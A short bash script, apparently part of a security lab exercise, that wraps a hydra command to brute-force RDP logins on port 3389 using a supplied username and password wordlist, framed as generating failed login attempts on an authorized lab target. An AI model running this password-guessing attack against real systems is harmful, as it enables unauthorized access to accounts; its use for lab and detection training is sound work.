#!/bin/bash
##################################################
# attack-failed-logins.sh
# Reference wrapper for Attack 3 (failed login attempts) from docs/attack-03-failed-logins.md
# Usage: ./attack-failed-logins.sh <target-ip> <username> <wordlist>
# Run only against a lab target you own or are authorized to test.
##################################################

if [ $# -ne 3 ]; then
    echo "Usage: $0 <target-ip> <username> <wordlist>"
    exit 1
fi

TARGET="$1"
USER="$2"
WORDLIST="$3"

hydra -s 3389 -V -l "$USER" -P "$WORDLIST" -e s -t 4 -w 15 "$TARGET" rdp
